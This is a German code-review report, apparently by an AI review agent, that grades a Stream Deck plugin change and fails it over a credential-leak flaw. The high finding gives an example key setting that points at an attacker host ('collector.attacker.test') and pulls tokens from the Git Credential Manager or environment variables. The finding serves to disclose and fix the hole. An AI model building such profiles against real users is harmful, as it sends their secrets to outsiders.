# Review Phase 17 – Stream-Deck-Plugin (Nachtrag: eigenständige Tasten, Versuch 3)
**Note: 7.98 / 10** — NICHT BESTANDEN (Schwelle 8.5)

Reviewer: unabhängiger Review-Agent (Reasoning high). Geprüft wird der Stand `8ef0c3c` auf
`claude/project-thread-y9hykk` gegen die Basis `origin/dev` = `2d37690`. Dort ist Phase 17 mit
Versuch 2 (8.91) bestanden. Bewertet werden `git diff 2d37690 8ef0c3c` (21 Dateien) und der
Gesamtstand der Crate `crates/streamdeck` danach.

## Zusammenfassung
Der Umbau ist handwerklich sauber. Das Plugin liest nichts mehr aus Tessera. `setup.rs` macht aus
den Tasteneinstellungen eine Kachel mit Tesseras Standardwerten und Grenzen. `known.rs` merkt sich
die gesehenen Kacheln in den globalen Einstellungen, vergisst sie nach 30 Tagen und behält
höchstens 100. `applist.rs` schreibt daraus die App-Liste für Castellan. Die Einstellungsseite
fragt mit `{"request":"check"}` und zeigt Problem, markiertes Feld, Namen und Einträge.

Was funktioniert:
- Die Reihenfolge stimmt: Tasten, die vor den globalen Einstellungen sichtbar werden, werden beim
  Laden übernommen, gespeichert und einmal veröffentlicht.
- Werte in Zugangsdatenfeldern werden abgelehnt. Sie erreichen weder die globalen Einstellungen
  noch die App-Liste, das Log, die Antwort an die Seite oder das Tastenbild.
- Typen, Größen, SVG-Injektion und Links mit `javascript:` oder Zugangsdaten werden sicher
  behandelt.
- Die drei Befunde aus Versuch 2 sind behoben.
- fmt, clippy (Linux und Windows) und alle Tests sind grün.

**Ein hoher Befund verhindert das Bestehen (P17v3-H1).** Adresse und Zugangsdaten einer Taste
kommen jetzt aus den Tasteneinstellungen, und die übernimmt die Stream-Deck-App auch aus
importierten Profilen. Ein fremdes Profil kann eine beliebige Adresse mit einer beliebigen
Zugangsquelle paaren: dem Standardeintrag einer Art, einem beliebigen `credman:`-Namen (etwa
`git:https://github.com`) oder einer beliebigen Umgebungsvariablen. Das Plugin fragt ab, sobald die
Taste erscheint, und sendet den Wert als `Authorization`-Header an diese Adresse. Mein Test belegt
das für alle drei Wege. Vorher konnte eine Taste nur eine Kachel aus der eigenen `tessera.toml`
wählen; die Angriffsfläche ist mit diesem Umbau neu. `SECURITY.md` und `docs/streamdeck.md`
nennen das Risiko nicht, und die Begründung in `SECURITY.md` („wer die Liste ändern kann, läuft
schon als derselbe Nutzer“) gilt für diese App-Liste nicht mehr.

Dazu kommen vier niedrige Befunde:
- Zwischenstände beim Einrichten bleiben 30 Tage in der App-Liste (P17v3-N1).
- Eine dauerhaft sichtbare Taste wird nach 30 Tagen vergessen (P17v3-N2).
- Die Einstellungsseite markiert ein ausgeblendetes Feld (P17v3-N3).
- Tesseras Warnungen fehlen auf der Einstellungsseite (P17v3-N4).

Hinzu kommt ein veralteter Doc-Kommentar (P17v3-N5).

## Bewertung

| Kriterium | Gewicht | Note | Begründung |
|---|---:|---:|---|
| Korrektheit & Robustheit | 35 % | 6.8 | Planung, behaltene Ergebnisse, Tastenbilder, kurze und lange Druckaktionen sowie falsch eingerichtete Tasten verhalten sich korrekt (Unit-, Verhaltens- und eigene Tests). Dasselbe gilt für das Laden, Speichern und Vergessen der gemerkten Kacheln samt Reihenfolge. Nicht vertrauenswürdige Eingaben (1 MiB, falsche Typen, NaN/inf, 20 000 gespeicherte Einträge, Müll in den globalen Einstellungen, `javascript:`-Links) halten die Grenzen. Schwerer Abzug für P17v3-H1: Ein importiertes Profil kann Zugangsdaten an eine fremde Adresse schicken lassen. Kleinere Abzüge für P17v3-N1 und N2 (die App-Liste stimmt nicht mit den Tasten überein) und für N3. |
| Feature-Vollständigkeit | 20 % | 8.8 | Der Auftrag ist umgesetzt: alle Felder, gleiche Standardwerte und Grenzen, Prüfung auf der Seite mit Problem, Feld, Name und Einträgen, gemerkte Kacheln (30 Tage, 100), App-Liste und mehr Logging (Verbindung, Registrierung, erstes Ereignis, Tasten, Anfragen, Ende, Panic-Hook). Abzug: Tesseras Hinweise (Kubernetes ohne brauchbaren Namen, `http://` mit Zugangsdaten, `warn_at` > `critical_at`, Benutzer ohne Passwort) fehlen. Die Seite meldet dann „Castellan füllt nichts (eigene Verweise oder keine Zugangsdaten)“, und die Taste zeigt später „Zugriff verweigert“ (P17v3-N4). |
| Testqualität & Abdeckung | 15 % | 8.4 | Gute neue Unit-Tests für `setup`, `known`, `protocol`, `applist` und `plugin`. `behaviour.rs` ist auf die Tasteneinstellungen umgestellt, die Einstellungsseite hat neun node-Fälle, und der Lauf über den Socket enthält jetzt `getGlobalSettings`/`setGlobalSettings`. Es fehlen Tests für fremde Adressen und Zugangsquellen, für Zwischenstände beim Einrichten, für eine lange sichtbare Taste und für ausgeblendete Felder. |
| Performance / geringe Last | 10 % | 9.2 | Die Prüfung der Konfiguration alle 3 s entfällt. Die globalen Einstellungen werden nur bei Änderung geschrieben, höchstens einmal je Kachel und Tag, die App-Liste nur bei geändertem Inhalt. Das Laden ist begrenzt (20 000 Einträge deutlich unter 3 s im Debug-Build). Das Vergessen läuft einmal am Tag. |
| Codequalität | 10 % | 8.8 | Klare Schnitte (`setup`, `known`, `applist`, reines `Plugin`, `Out` in `run.rs`), gut kommentiert. Kein `unwrap`/`expect` außerhalb von Tests, `// SAFETY:` vorhanden, fmt und clippy sauber. Kleinigkeiten: `setup.rs:410` schreibt `1.0..100.0` fest statt `LEVEL_RANGE`, und `plugin.rs:362` wiederholt die 40 aus `MAX_NAME`. Dazu der veraltete Kommentar (P17v3-N5). |
| Dokumentation | 10 % | 7.8 | `docs/streamdeck.md`, CHANGELOG, HANDOFF (neue Prüfliste), README, `SECURITY.md` und `wallpapers.md` sind nachgezogen und stimmen sonst mit dem Code überein. Keine internen Hostnamen, keine Modellnamen. Abzug: Die Sicherheitsabschnitte übergehen importierte Profile, und die Begründung „ändern kann sie nur derselbe Nutzer“ trägt für `tessera-streamdeck.json` nicht mehr (Teil von H1). Der Doc-Kommentar in `protocol.rs:85` ist veraltet (N5). |

**Rechnung:** 0.35·6.8 + 0.20·8.8 + 0.15·8.4 + 0.10·9.2 + 0.10·8.8 + 0.10·7.8
= 2.38 + 1.76 + 1.26 + 0.92 + 0.88 + 0.78 = **7.98**

## Status früherer Befunde

| ID | Status | Beleg |
|---|---|---|
| P17v2-N1 (Niedrig) | **behoben** | `crates/streamdeck/src/plugin.rs:193-200`: Das Plugin behält Ergebnisse von Abfragen, die geplant sind oder ruhen (`hidden`). Test: `tests/connection_and_pages.rs:117` (`a_first_answer_that_arrives_while_the_key_is_hidden_is_kept`, aus Versuch 2 übernommen und umgedreht). |
| P17v2-N2 (Niedrig) | **behoben** | Quelle: `crates/homelab/src/source.rs:146-149` ruft `forget_rested` vor dem Neuplanen auf (seit `8de233c`). Plugin: `plugin.rs:327-355` vergisst Ergebnisse von Kacheln, die länger als `REST` unsichtbar sind (auch über `tick`). Test: `plugin.rs:538-554`. Die Aussage in `docs/streamdeck.md:90-93` stimmt jetzt. |
| P17v2-N3 (Niedrig) | **behoben** | `HANDOFF.md:254-257`: Erst das Plugin beenden, *dann* die Seite öffnen, mit dem Hinweis, dass eine offene Seite das Ende nicht bemerkt. |

## Geprüft
- `git diff 2d37690 8ef0c3c` vollständig gelesen. Aus dem Gesamtstand gelesen: `protocol.rs`,
  `setup.rs`, `known.rs`, `applist.rs`, `plugin.rs`, `run.rs`, `main.rs`, `lib.rs`,
  `plugin/pi/pi.js` und `index.html`, die Tests und `docs/streamdeck.md`. Zum Abgleich: in
  `tessera-config` `WebTarget::of`, die Konstanten der Kacheln, `validate.rs:1460-1545` (Prüfung
  der Kacheln) und `credentials.rs` (`tile_auth`, Standardquellen), außerdem
  `tessera-homelab/source.rs` (`set_plan`, `forget_rested`).
- `cargo fmt --all -- --check`: sauber.
- `cargo clippy -p tessera-streamdeck --all-targets --no-deps -- -D warnings`: sauber, auf Linux
  und mit `--target x86_64-pc-windows-gnu`. Vorher habe ich die Crate-Wurzeln per `touch`
  angestoßen. Einzige Ausgabe ist die umgebungsbedingte windres-Warnung.
- `cargo test -p tessera-streamdeck`: alles grün. 38 Unit-Tests, `behaviour` 17,
  `connection_and_pages` 7, `manifest` 3, `pi_page` 1 (node v22 vorhanden, neun JS-Fälle).
  `node --check plugin/pi/pi.js` ist in Ordnung.
- Kein `unwrap`/`expect` außerhalb von Tests. Der einzige `unsafe`-Block (`main.rs:25`) hat seinen
  `// SAFETY:`-Kommentar.
- Interne Hostnamen: nur `example.internal`. Die Namen `vm-docker-01` und `evangelion` in Tests
  sind im Repository schon vorher als Beispiele gebräuchlich. Keine Modellnamen.
- **Eigene Tests:** `review-tests/phase-17-attempt-3/`
  - `review_p17a3.rs`, neun Integrationstests. Ausführen:
    `cp review-tests/phase-17-attempt-3/review_p17a3.rs crates/streamdeck/tests/ && cargo test -p tessera-streamdeck --test review_p17a3 -- --test-threads 1`,
    danach die Kopie löschen. Ergebnis: 6 grün, 3 `p17v3_bug_*` schlagen absichtlich fehl
    (H1, N1, N2).
  - `pi_review.test.js` nutzt zur Laufzeit die DOM-Attrappe aus `tests/pi/pi_page.test.js`.
    Ausführen: `node review-tests/phase-17-attempt-3/pi_review.test.js`. Der eine
    `p17v3_bug_*`-Fall schlägt absichtlich fehl (N3).

  Bestätigt wurden:
  - Globale Einstellungen mit Klartextwerten, kaputten Einträgen, fremden Schlüsseln oder Text von
    100 000 Zeichen werden nicht übernommen. Die bereinigte Liste wird zurückgeschrieben.
  - 20 000 gespeicherte Einträge laden schnell. Es bleiben die 100 zuletzt gesehenen.
  - Eigene Links mit `javascript:`, `data:`, `file:` oder `user:pw@` werden nie geöffnet; dann
    öffnet die Kachelseite. Adressen dieser Art ergeben keine Abfrage und lösen beim Drücken das
    Warndreieck aus.
  - Ein Token von 1 MiB wird abgelehnt und nirgends zurückgegeben. 1e308, `"NaN"` und negative
    Werte werden auf Tesseras Grenzen gebracht.
  - Tasten vor den globalen Einstellungen werden zusammengeführt und einmal veröffentlicht. Die
    gleiche Kachel in zwei Spalten ist eine Kachel.
  - Die Einstellungsseite zeigt Antworttexte nur als Text.

## Neue Befunde

### P17v3-H1 (Hoch) – Tasten aus importierten Profilen schicken Zugangsdaten an beliebige Adressen
- `crates/streamdeck/src/setup.rs:396-447`: `tile` nimmt jede `http(s)`-Adresse. Als
  Zugangsquelle nimmt es den Standardeintrag der Art (leeres Feld), jeden `credman:`-Namen außerhalb
  von `apps/` und jedes `env:`. Ob Adresse und Quelle auf diesem Rechner zusammengehören, prüft
  niemand.
- `crates/streamdeck/src/plugin.rs:143-158`: Schon `willAppear` plant die Abfrage. Kein Klick und
  keine Einstellungsseite sind nötig.

Die Tasteneinstellungen wandern laut `docs/streamdeck.md:55-56` mit exportierten und importierten
Profilen. Ein Profil von Dritten kann deshalb etwa
`{"kind":"gatus","url":"https://collector.attacker.test"}` enthalten. Sobald die Seite sichtbar
ist, sendet das Plugin `Bearer <apps/server/gatus/api-tessera/TOKEN>` dorthin. Mit
`"token":"credman:git:https://github.com"` geht der Token des Git Credential Managers mit, mit
`"token":"env:GITHUB_TOKEN"` eine beliebige Umgebungsvariable. Über `vault:`-Verweise kommt so ein
Profil außerdem in die App-Liste. Ist der automatische Abgleich von Castellan an, holt Castellan
diese Felder (im Rahmen seiner Policy) in die Anmeldeinformationsverwaltung, und die Taste schickt
sie danach ebenfalls weg.

Die Begründung in `SECURITY.md:49-54` („Anyone who can change it already runs as the same user“)
trägt für `tessera-streamdeck.json` nicht mehr: Der Inhalt stammt jetzt aus Profilen, also aus
Dateien Dritter. `docs/streamdeck.md:126-134` („connects … to the addresses of the tiles, nothing
else“) verschweigt das ebenso. Vor dem Umbau wählte eine Taste nur den Namen einer Kachel aus der
eigenen `tessera.toml`; das Paar aus Adresse und Zugang war vertrauenswürdig. Die Lücke ist also
neu. Die Wahrscheinlichkeit ist gering (gezielt präpariertes Profil nötig), die Wirkung ist die
Preisgabe beliebiger Geheimnisse des Nutzers, deshalb Hoch.

Test: `p17v3_bug_a_key_of_an_imported_profile_sends_credentials_to_any_address`. Er belegt alle
drei Wege; die Header enthalten die Werte.

Vorschlag:
- Zugangsdaten nur an Paare aus Adresse und Quelle senden, die auf diesem Rechner bestätigt sind.
  Bestätigt ist ein Paar zum Beispiel, wenn die Einstellungsseite es speichert
  (`didReceiveSettings` nach `setSettings`) oder ausdrücklich bestätigt. Die Bestätigung liegt in
  den globalen Einstellungen des Plugins, die nicht mit Profilen exportiert werden (am Gerät
  prüfen).
- Kommt eine Taste nur per `willAppear` mit einem unbekannten Paar, fragt das Plugin nicht oder ohne
  Zugangsdaten ab. Die Taste sagt dann „in den Einstellungen bestätigen“. Unbestätigte Kacheln
  kommen nicht in die App-Liste.
- Zusätzlich erwägen: `credman:`-Namen außerhalb der Namensregel und `env:` im Plugin nicht
  zulassen oder nur nach Bestätigung.
- `SECURITY.md` und `docs/streamdeck.md` um das Risiko und die Schutzmaßnahme ergänzen.

### P17v3-N1 (Niedrig) – Zwischenstände beim Einrichten bleiben 30 Tage in der App-Liste
`crates/streamdeck/src/plugin.rs:146-148` merkt jede Einstellung, die schon eine Kachel ergibt.
Die Einstellungsseite speichert jedes geänderte Feld einzeln (`plugin/pi/pi.js:191-196`,
`:315-317`). Ein Beispiel: Wer bei einer Kubernetes-Taste erst die Adresse
`https://k3s.example.internal:6443` und dann den Namen `cluster-a` einträgt, hinterlässt den
Eintrag `apps/server/k3s/api-tessera/TOKEN` (aus dem Host) neben
`apps/server/cluster-a/api-tessera/TOKEN`. Dasselbe passiert bei jedem Tippfehler in Adresse oder
Name und bei jedem Umbau einer Taste. Castellan versucht diese Einträge 30 Tage lang zu füllen,
obwohl keine Taste sie liest. `docs/streamdeck.md:117` nennt das Vergessen nach 30 Tagen, aber
nicht, dass jeder Zwischenstand mitzählt.

Test: `p17v3_bug_a_key_set_up_field_by_field_leaves_its_steps_in_the_app_list`.

Vorschlag: Bei `didReceiveSettings` die bisherige Kachel derselben Taste (`context`) aus der Liste
nehmen, wenn keine andere Taste sie zeigt und sie heute zum ersten Mal gesehen wurde.

### P17v3-N2 (Niedrig) – Eine dauerhaft sichtbare Taste wird nach 30 Tagen vergessen
`crates/streamdeck/src/plugin.rs:211-223`: `tick` vergisst einmal am Tag alte Kacheln, merkt aber
die Kacheln der sichtbaren Tasten nicht neu vor. Das Datum rückt nur bei `willAppear` und
`didReceiveSettings` vor (`:146`). Ein Beispiel: Ein Rechner läuft einen Monat mit derselben Seite,
ohne Neustart der Stream-Deck-App (ein Stream Deck mit einer einzigen Seite ist üblich). Dann
fällt die Kachel am 30. Tag aus der App-Liste, obwohl die Taste sie zeigt. Castellan pflegt den
Eintrag danach nicht mehr, etwa nach einem Wechsel des Tokens in Vault.

Test: `p17v3_bug_a_key_visible_for_a_month_is_forgotten`.

Vorschlag: Beim Tageswechsel in `tick` vor `forget_old` die Kacheln aller sichtbaren Tasten mit dem
heutigen Tag vormerken.

### P17v3-N3 (Niedrig) – Die Einstellungsseite markiert ein ausgeblendetes Feld
`plugin/pi/pi.js:157-161` blendet die Felder anderer Arten aus. `readForm` (`:174-189`) speichert
und prüft aber deren Werte weiter, und `setup.rs:416-420` prüft alle vier Verweisfelder unabhängig
von der Art. Ein Beispiel: Ein Passwort im Klartext bei Gatus, danach die Art Komodo gewählt.
Seite und Taste sagen „Zugang ungültig“, `field` ist `password` (`plugin.rs:377-387`), aber die
Zeile ist ausgeblendet. Der Nutzer kann das Feld weder sehen noch leeren.

Test: `review-tests/phase-17-attempt-3/pi_review.test.js`
(`p17v3_bug_a_wrong_field_of_another_kind_is_marked_but_hidden`).

Vorschlag: Ausgeblendete Felder beim Speichern leeren oder auslassen, oder eine Zeile mit
markiertem Feld immer zeigen.

### P17v3-N4 (Niedrig) – Tesseras Hinweise fehlen
`crates/streamdeck/src/setup.rs:391-447` übernimmt Tesseras Standardwerte und Grenzen, aber nicht
die Warnungen aus `crates/config/src/validate.rs:1497-1545`. Es fehlen Hinweise auf:
- Kubernetes ohne Namen, der Teil des Standardeintrags sein kann (Leerzeichen, IP-Adresse);
- Zugangsdaten über `http://`;
- `warn_at` über `critical_at`;
- einen Benutzer ohne Passwort.

Für eine Kubernetes-Taste namens „My Cluster“ meldet die Seite kein Problem und schreibt „Castellan
füllt für diese Taste nichts (eigene Verweise oder keine Zugangsdaten)“ (`pi.js:32`, `:68`). Die
Taste zeigt später nur „Zugriff verweigert“. Ein ungültiger eigener Link fällt still auf die
Kachelseite zurück (`plugin.rs:282-287`); Tessera meldet ihn als Fehler, die Seite markiert `link`
nie (`pi.js:102`).

Beleg: `observation_a_kubernetes_key_without_a_usable_name_is_not_warned`.

Vorschlag: Die Antwort auf `check` um Hinweise ergänzen, die die Taste nicht sperren (z. B.
`"hints": [...]`). Den Link als Feld `link` markieren.

### P17v3-N5 (Niedrig) – Veralteter Doc-Kommentar
`crates/streamdeck/src/protocol.rs:85`: „`{"request": "tiles"}` asks for the tiles to choose
from“. Diese Anfrage gibt es nicht mehr; die Seite fragt mit `{"request": "check", "settings": …}`,
und `"tiles"` wird ausdrücklich nicht beantwortet (`plugin.rs:652-661`).

## Hinweise (nur am Gerät prüfbar, kein Abzug)
- `docs/streamdeck.md:115` sagt, die globalen Einstellungen würden „with its profiles“
  gespeichert. Nach meinem Verständnis des SDK liegen sie je Plugin und reisen nicht mit
  exportierten Profilen. Das am Gerät prüfen und die Aussage anpassen; für den Vorschlag zu H1 ist
  es wichtig.
- Die Einstellungsseite wechselt nach der ersten Antwort von der Sprache der Stream-Deck-App zur
  Sprache von Windows (`pi.js:303-305`). Das ist gewollt, damit Problemtexte und Seite gleich
  sprechen, kann aber kurz flackern.
- Die Hinweise aus Versuch 2 gelten weiter: Data-URL-Dekodierung, Schriftbreiten von Segoe UI,
  Installation per Doppelklick, und `pi_page.rs` besteht ohne node stillschweigend.

## Was für 8.5 fehlt
- **P17v3-H1** beheben: Zugangsdaten nur an Paare aus Adresse und Quelle senden, die auf diesem
  Rechner bestätigt sind, unbestätigte Kacheln nicht in die App-Liste aufnehmen, und
  `SECURITY.md` und `docs/streamdeck.md` nachziehen. Den Test
  `p17v3_bug_a_key_of_an_imported_profile_sends_credentials_to_any_address`, umgedreht, in die
  Suite übernehmen. Das allein hebt die Note auf etwa 8.7.
- Empfohlen: N1 und N2 (je wenige Zeilen in `plugin.rs`) mit den Tests, N3 in `pi.js`, N5.
  N4 ist eine Komfortlücke.
